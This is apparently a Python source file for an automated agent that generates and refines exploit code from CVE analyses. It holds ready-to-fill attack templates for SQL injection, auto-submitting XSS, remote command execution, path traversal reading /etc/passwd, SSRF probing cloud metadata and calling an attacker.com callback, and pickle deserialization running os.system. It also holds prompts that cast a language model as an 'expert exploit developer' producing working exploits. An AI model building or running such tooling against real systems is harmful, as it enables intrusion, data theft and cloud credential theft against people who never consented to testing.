"""
Generator Agent for creating exploit code.

Generates proof-of-concept exploits based on vulnerability analysis.
Uses templates for common patterns and LLMs for complex vulnerabilities.
"""

from typing import Any, Optional

import structlog

from src.agents.base_agent import BaseAgent
from src.communication.agent_registry import AgentCapability
from src.communication.protocol import (
    ActionType,
    Message,
    ResponseMessage,
)
from src.config.settings import settings
from src.utils.exceptions import GenerationException

logger = structlog.get_logger()


class ExploitTemplate:
    """Templates for common exploit types."""

    SQL_INJECTION = """#!/usr/bin/env python3
\"\"\"
SQL Injection Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys

# Configuration
TARGET_URL = "{target_url}"
VULNERABLE_PARAM = "{param}"

def exploit():
    \"\"\"Execute SQL injection attack.\"\"\"
    # SQL injection payload
    payload = "{payload}"

    params = {{
        VULNERABLE_PARAM: payload
    }}

    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Payload: {{payload}}")

    try:
        response = requests.get(TARGET_URL, params=params, timeout=10)

        if response.status_code == 200:
            print("[+] Request successful")
            print(f"[+] Response length: {{len(response.text)}}")

            # Check for success indicators
            if {success_check}:
                print("[+] EXPLOITATION SUCCESSFUL!")
                return True
            else:
                print("[-] Exploitation may have failed")
                return False
        else:
            print(f"[-] Request failed with status: {{response.status_code}}")
            return False

    except Exception as e:
        print(f"[-] Error: {{e}}")
        return False

if __name__ == "__main__":
    success = exploit()
    sys.exit(0 if success else 1)
"""

    XSS = """<!DOCTYPE html>
<html>
<head>
    <title>XSS Exploit - {cve_id}</title>
</head>
<body>
    <h1>XSS Proof of Concept</h1>
    <p>Target: {target_url}</p>

    <script>
    // XSS Payload
    function exploit() {{
        var payload = '{payload}';
        var targetUrl = '{target_url}';

        // Inject payload
        var form = document.createElement('form');
        form.method = 'POST';
        form.action = targetUrl;

        var input = document.createElement('input');
        input.name = '{param}';
        input.value = payload;
        form.appendChild(input);

        document.body.appendChild(form);
        form.submit();
    }}

    // Auto-execute
    window.onload = function() {{
        console.log('[*] Executing XSS exploit...');
        exploit();
    }};
    </script>
</body>
</html>
"""

    RCE = """#!/usr/bin/env python3
\"\"\"
Remote Code Execution Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys

TARGET_URL = "{target_url}"
COMMAND = "{command}"

def exploit():
    \"\"\"Execute remote code execution attack.\"\"\"
    # RCE payload
    payload = {{
        "{param}": COMMAND
    }}

    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Command: {{COMMAND}}")

    try:
        response = requests.post(TARGET_URL, data=payload, timeout=10)

        print(f"[*] Status Code: {{response.status_code}}")
        print(f"[*] Response:\\n{{response.text[:500]}}")

        # Check if command executed
        if "root" in response.text or "uid=" in response.text:
            print("[+] REMOTE CODE EXECUTION SUCCESSFUL!")
            return True
        else:
            print("[!] Execution status unclear")
            return False

    except Exception as e:
        print(f"[-] Error: {{e}}")
        return False

if __name__ == "__main__":
    exploit()
"""

    DIRECTORY_TRAVERSAL = """#!/usr/bin/env python3
\"\"\"
Directory Traversal Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys

TARGET_URL = "{target_url}"
TARGET_FILE = "{target_file}"

def exploit():
    \"\"\"Execute directory traversal attack.\"\"\"
    # Directory traversal payloads
    payloads = [
        f"../../../{{TARGET_FILE}}",
        f"....//....//....//{{TARGET_FILE}}",
        f"..%2f..%2f..%2f{{TARGET_FILE}}",
        f"..%252f..%252f..%252f{{TARGET_FILE}}",
    ]

    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Attempting to read: {{TARGET_FILE}}")

    for i, payload in enumerate(payloads, 1):
        print(f"\\n[*] Payload {{i}}/{{len(payloads)}}: {{payload}}")

        try:
            # Test with GET parameter
            response = requests.get(
                TARGET_URL,
                params={{"{param}": payload}},
                timeout=10
            )

            print(f"[*] Status Code: {{response.status_code}}")

            # Check for successful file read
            if response.status_code == 200 and len(response.text) > 0:
                # Look for file content indicators
                if any(indicator in response.text.lower() for indicator in ["root:", "etc/", "usr/", "[extensions]"]):
                    print("[+] DIRECTORY TRAVERSAL SUCCESSFUL!")
                    print(f"[+] File content (first 200 chars):\\n{{response.text[:200]}}")
                    return True

        except Exception as e:
            print(f"[-] Payload {{i}} failed: {{e}}")

    print("[-] All payloads failed")
    return False

if __name__ == "__main__":
    success = exploit()
    sys.exit(0 if success else 1)
"""

    SSRF = """#!/usr/bin/env python3
\"\"\"
Server-Side Request Forgery (SSRF) Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys
import time

TARGET_URL = "{target_url}"
CALLBACK_URL = "{callback_url}"

def exploit():
    \"\"\"Execute SSRF attack.\"\"\"
    # SSRF payloads targeting internal services
    payloads = [
        "http://localhost/admin",
        "http://127.0.0.1:8080/",
        "http://169.254.169.254/latest/meta-data/",  # AWS metadata
        "http://metadata.google.internal/",  # GCP metadata
        "file:///etc/passwd",
        CALLBACK_URL if CALLBACK_URL else "http://attacker.com/callback",
    ]

    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Testing SSRF payloads...")

    for i, payload in enumerate(payloads, 1):
        print(f"\\n[*] Payload {{i}}/{{len(payloads)}}: {{payload}}")

        try:
            response = requests.post(
                TARGET_URL,
                data={{"{param}": payload}},
                json={{"{param}": payload}},
                timeout=10
            )

            print(f"[*] Status Code: {{response.status_code}}")
            print(f"[*] Response length: {{len(response.text)}}")

            # Check for SSRF success indicators
            if response.status_code == 200:
                content = response.text.lower()

                # Check for internal service responses
                if any(indicator in content for indicator in [
                    "root:",
                    "ami-id",
                    "instance-id",
                    "metadata",
                    "internal",
                    "localhost",
                ]):
                    print("[+] SSRF SUCCESSFUL!")
                    print(f"[+] Response (first 300 chars):\\n{{response.text[:300]}}")
                    return True

        except requests.exceptions.Timeout:
            print("[!] Request timed out - possible SSRF to slow service")
        except Exception as e:
            print(f"[-] Payload {{i}} error: {{e}}")

    print("[-] No clear SSRF success detected")
    return False

if __name__ == "__main__":
    success = exploit()
    sys.exit(0 if success else 1)
"""

    DESERIALIZATION = """#!/usr/bin/env python3
\"\"\"
Deserialization Exploit for {cve_id}

Target: {target_url}
Vulnerability: {description}
\"\"\"

import requests
import sys
import base64
import pickle

TARGET_URL = "{target_url}"

def exploit():
    \"\"\"Execute deserialization attack.\"\"\"
    print(f"[*] Targeting: {{TARGET_URL}}")
    print(f"[*] Creating malicious serialized payload...")

    # Create a simple payload that executes a command
    class ExploitPayload:
        def __reduce__(self):
            import os
            # Safe command for testing
            return (os.system, ('echo "DESERIALIZATION SUCCESSFUL"',))

    try:
        # Serialize the payload
        serialized = pickle.dumps(ExploitPayload())
        payload_b64 = base64.b64encode(serialized).decode()

        print(f"[*] Payload size: {{len(payload_b64)}} bytes")

        # Send payload
        response = requests.post(
            TARGET_URL,
            data={{"{param}": payload_b64}},
            cookies={{"{param}": payload_b64}},
            headers={{"X-Serialized-Data": payload_b64}},
            timeout=10
        )

        print(f"[*] Status Code: {{response.status_code}}")
        print(f"[*] Response:\\n{{response.text[:500]}}")

        # Check for successful deserialization
        if "DESERIALIZATION SUCCESSFUL" in response.text:
            print("[+] DESERIALIZATION ATTACK SUCCESSFUL!")
            return True
        elif response.status_code == 500:
            print("[!] Server error - payload may have executed")
            return True
        else:
            print("[-] Attack status unclear")
            return False

    except Exception as e:
        print(f"[-] Error: {{e}}")
        return False

if __name__ == "__main__":
    success = exploit()
    sys.exit(0 if success else 1)
"""


class GeneratorAgent(BaseAgent):
    """
    Generator agent for exploit code creation.

    Generates exploits using:
    - Templates for common vulnerability types
    - LLM for complex or novel vulnerabilities
    - Refinement based on validation feedback
    """

    def __init__(
        self,
        agent_id: str = "generator-1",
        redis_client: Optional[Any] = None,
        agent_registry: Optional[Any] = None,
    ):
        """
        Initialize generator agent.

        Args:
            agent_id: Unique agent identifier
            redis_client: Redis client instance
            agent_registry: Agent registry instance
        """
        super().__init__(
            agent_id=agent_id,
            agent_type="generator",
            redis_client=redis_client,
            agent_registry=agent_registry,
        )

        self.settings = settings
        self.llm_client = None  # Initialized on start

        self.logger = logger.bind(
            component="generator_agent",
            agent_id=self.agent_id,
        )

    def get_capabilities(self) -> list[AgentCapability]:
        """Return generator capabilities."""
        return [
            AgentCapability(
                action=ActionType.GENERATE_EXPLOIT.value,
                description="Generate exploit code based on analysis",
                parameters={
                    "cve_id": "string (required)",
                    "analysis": "dict (required)",
                    "target_url": "string (optional)",
                    "workflow_id": "string (optional)",
                },
                timeout=600,
            ),
            AgentCapability(
                action=ActionType.REFINE_EXPLOIT.value,
                description="Refine exploit based on validation feedback",
                parameters={
                    "cve_id": "string (required)",
                    "exploit_code": "string (required)",
                    "feedback": "dict (required)",
                },
                timeout=600,
            ),
        ]

    async def start(self) -> None:
        """Start the agent and initialize LLM client."""
        try:
            if self.settings.llm.primary_provider == "openai":
                from langchain_openai import ChatOpenAI
                self.llm_client = ChatOpenAI(
                    model=self.settings.llm.openai_model,
                    temperature=0.7,  # Higher temp for creativity
                    max_tokens=4096,  # Default max tokens
                    api_key=self.settings.llm.openai_api_key,
                )
            elif self.settings.llm.primary_provider == "anthropic":
                from langchain_anthropic import ChatAnthropic
                self.llm_client = ChatAnthropic(
                    model=self.settings.llm.anthropic_model,
                    temperature=0.7,  # Higher temp for creativity
                    max_tokens=4096,  # Default max tokens
                    api_key=self.settings.llm.anthropic_api_key,
                )

            self.logger.info("llm_client_initialized")

        except Exception as e:
            self.logger.error("llm_initialization_failed", error=str(e))
            # Continue without LLM - can still use templates
            self.llm_client = None

        await super().start()

    async def handle_message(self, message: Message) -> Optional[ResponseMessage]:
        """Handle incoming generation requests."""
        try:
            if message.action == ActionType.GENERATE_EXPLOIT:
                return await self._handle_generate_exploit(message)
            elif message.action == ActionType.REFINE_EXPLOIT:
                return await self._handle_refine_exploit(message)
            else:
                self.logger.warning("unknown_action", action=message.action)
                return message.create_response(
                    self.agent_id,
                    {},
                    error={"message": f"Unknown action: {message.action}"},
                )

        except Exception as e:
            self.logger.error(
                "message_handling_error",
                error=str(e),
                message_id=message.message_id,
            )
            return message.create_response(
                self.agent_id,
                {},
                error={"message": str(e), "type": type(e).__name__},
            )

    async def _handle_generate_exploit(self, message: Message) -> ResponseMessage:
        """Handle exploit generation request."""
        cve_id = message.payload.get("cve_id")
        analysis = message.payload.get("analysis")
        target_url = message.payload.get("target_url", "http://localhost:8080")
        workflow_id = message.payload.get("workflow_id")

        if not cve_id or not analysis:
            raise GenerationException("cve_id and analysis are required")

        self.logger.info(
            "generating_exploit",
            cve_id=cve_id,
            workflow_id=workflow_id,
        )

        try:
            # Determine vulnerability type
            vuln_type = analysis.get("vulnerability_type", "").lower()

            # Generate exploit
            if "sqli" in vuln_type or "sql injection" in vuln_type:
                exploit = self._generate_sqli_exploit(cve_id, analysis, target_url)
            elif "xss" in vuln_type or "cross-site scripting" in vuln_type:
                exploit = self._generate_xss_exploit(cve_id, analysis, target_url)
            elif "rce" in vuln_type or "remote code execution" in vuln_type:
                exploit = self._generate_rce_exploit(cve_id, analysis, target_url)
            elif "directory traversal" in vuln_type or "path traversal" in vuln_type:
                exploit = self._generate_directory_traversal_exploit(cve_id, analysis, target_url)
            elif "ssrf" in vuln_type or "server-side request forgery" in vuln_type:
                exploit = self._generate_ssrf_exploit(cve_id, analysis, target_url)
            elif "deserialization" in vuln_type or "unsafe deserialization" in vuln_type:
                exploit = self._generate_deserialization_exploit(cve_id, analysis, target_url)
            else:
                # Use LLM for other types
                exploit = await self._generate_with_llm(cve_id, analysis, target_url)

            self.logger.info(
                "exploit_generated",
                cve_id=cve_id,
                exploit_length=len(exploit["code"]),
            )

            return message.create_response(
                self.agent_id,
                {
                    "cve_id": cve_id,
                    "workflow_id": workflow_id,
                    "exploit": exploit,
                },
            )

        except Exception as e:
            self.logger.error("generation_failed", error=str(e), cve_id=cve_id)
            return message.create_response(
                self.agent_id,
                {"cve_id": cve_id},
                error={"message": str(e), "type": type(e).__name__},
            )

    async def _handle_refine_exploit(self, message: Message) -> ResponseMessage:
        """Handle exploit refinement request."""
        cve_id = message.payload.get("cve_id")
        exploit_code = message.payload.get("exploit_code")
        feedback = message.payload.get("feedback")

        if not all([cve_id, exploit_code, feedback]):
            raise GenerationException("cve_id, exploit_code, and feedback are required")

        self.logger.info("refining_exploit", cve_id=cve_id)

        try:
            # Refine with LLM
            refined_exploit = await self._refine_with_llm(
                cve_id,
                exploit_code,
                feedback,
            )

            self.logger.info("exploit_refined", cve_id=cve_id)

            return message.create_response(
                self.agent_id,
                {
                    "cve_id": cve_id,
                    "exploit": refined_exploit,
                },
            )

        except Exception as e:
            self.logger.error("refinement_failed", error=str(e), cve_id=cve_id)
            return message.create_response(
                self.agent_id,
                {"cve_id": cve_id},
                error={"message": str(e), "type": type(e).__name__},
            )

    def _generate_sqli_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate SQL injection exploit from template."""
        # Extract info from analysis
        description = analysis.get("exploit_strategy", "SQL Injection")

        # Common SQLi payloads
        payload = "' OR '1'='1"
        param = "id"  # Common parameter
        success_check = "'admin' in response.text or 'root' in response.text"

        code = ExploitTemplate.SQL_INJECTION.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            payload=payload,
            param=param,
            success_check=success_check,
        )

        return {
            "code": code,
            "language": "python",
            "type": "sql_injection",
            "usage": f"python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify TARGET_URL and VULNERABLE_PARAM as needed",
        }

    def _generate_xss_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate XSS exploit from template."""
        payload = "<script>alert('XSS')</script>"
        param = "comment"

        code = ExploitTemplate.XSS.format(
            cve_id=cve_id,
            target_url=target_url,
            payload=payload,
            param=param,
        )

        return {
            "code": code,
            "language": "html",
            "type": "xss",
            "usage": "Open exploit.html in browser",
            "dependencies": [],
            "notes": "Configure target URL in the HTML file",
        }

    def _generate_rce_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate RCE exploit from template."""
        description = analysis.get("exploit_strategy", "Remote Code Execution")
        command = "id"  # Safe test command
        param = "cmd"

        code = ExploitTemplate.RCE.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            command=command,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "rce",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify COMMAND to execute different commands",
        }

    def _generate_directory_traversal_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate directory traversal exploit from template."""
        description = analysis.get("exploit_strategy", "Directory Traversal")
        target_file = "etc/passwd"  # Common target
        param = "file"  # Common parameter name

        code = ExploitTemplate.DIRECTORY_TRAVERSAL.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            target_file=target_file,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "directory_traversal",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify TARGET_FILE to read different files",
        }

    def _generate_ssrf_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate SSRF exploit from template."""
        description = analysis.get("exploit_strategy", "Server-Side Request Forgery")
        callback_url = "http://attacker.example.com/callback"  # Placeholder
        param = "url"  # Common parameter name

        code = ExploitTemplate.SSRF.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            callback_url=callback_url,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "ssrf",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify CALLBACK_URL for external verification",
        }

    def _generate_deserialization_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate deserialization exploit from template."""
        description = analysis.get("exploit_strategy", "Unsafe Deserialization")
        param = "data"  # Common parameter name

        code = ExploitTemplate.DESERIALIZATION.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "deserialization",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Payload uses pickle serialization - modify for other formats",
        }

    async def _generate_with_llm(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate exploit using LLM for complex vulnerabilities."""
        if not self.llm_client:
            raise GenerationException("LLM not available for complex exploit generation")

        from langchain_core.prompts import ChatPromptTemplate

        prompt = ChatPromptTemplate.from_messages([
            ("system", """You are an expert exploit developer creating proof-of-concept exploits.
Generate working exploit code that is:
- Well-documented
- Uses ethical hacking practices
- Includes error handling
- Has clear usage instructions"""),
            ("user", """Create a proof-of-concept exploit for:

CVE ID: {cve_id}
Vulnerability Type: {vuln_type}
Attack Strategy: {strategy}
Attack Vectors: {vectors}
Target URL: {target_url}

Generate complete exploit code with:
1. Proper imports and setup
2. Clear documentation
3. Error handling
4. Usage instructions

Provide the exploit in the language best suited for this vulnerability (Python, JavaScript, Bash, etc.).
"""),
        ])

        chain = prompt | self.llm_client

        try:
            result = await chain.ainvoke({
                "cve_id": cve_id,
                "vuln_type": analysis.get("vulnerability_type", "unknown"),
                "strategy": analysis.get("exploit_strategy", ""),
                "vectors": str(analysis.get("attack_vectors", [])),
                "target_url": target_url,
            })

            content = result.content if hasattr(result, 'content') else str(result)

            return {
                "code": content,
                "language": "python",  # Default
                "type": analysis.get("vulnerability_type", "unknown"),
                "usage": "See code comments",
                "dependencies": [],
                "notes": "LLM-generated exploit - review before use",
            }

        except Exception as e:
            self.logger.error("llm_generation_failed", error=str(e))
            raise GenerationException(f"Failed to generate exploit with LLM: {e}")

    async def _refine_with_llm(
        self,
        cve_id: str,
        exploit_code: str,
        feedback: dict,
    ) -> dict:
        """Refine exploit based on validation feedback."""
        if not self.llm_client:
            # Return original if no LLM
            return {
                "code": exploit_code,
                "notes": "Refinement requires LLM (not available)",
            }

        from langchain_core.prompts import ChatPromptTemplate

        prompt = ChatPromptTemplate.from_messages([
            ("system", """You are an exploit developer refining exploit code based on testing feedback."""),
            ("user", """Refine this exploit code:

```
{exploit_code}
```

Validation Feedback:
{feedback}

Improve the exploit to address the feedback. Return the complete refined exploit code."""),
        ])

        chain = prompt | self.llm_client

        try:
            result = await chain.ainvoke({
                "exploit_code": exploit_code[:4000],
                "feedback": str(feedback),
            })

            content = result.content if hasattr(result, 'content') else str(result)

            return {
                "code": content,
                "language": "python",
                "notes": "Refined based on validation feedback",
            }

        except Exception as e:
            self.logger.error("refinement_llm_failed", error=str(e))
            return {
                "code": exploit_code,
                "notes": f"Refinement failed: {e}",
            }
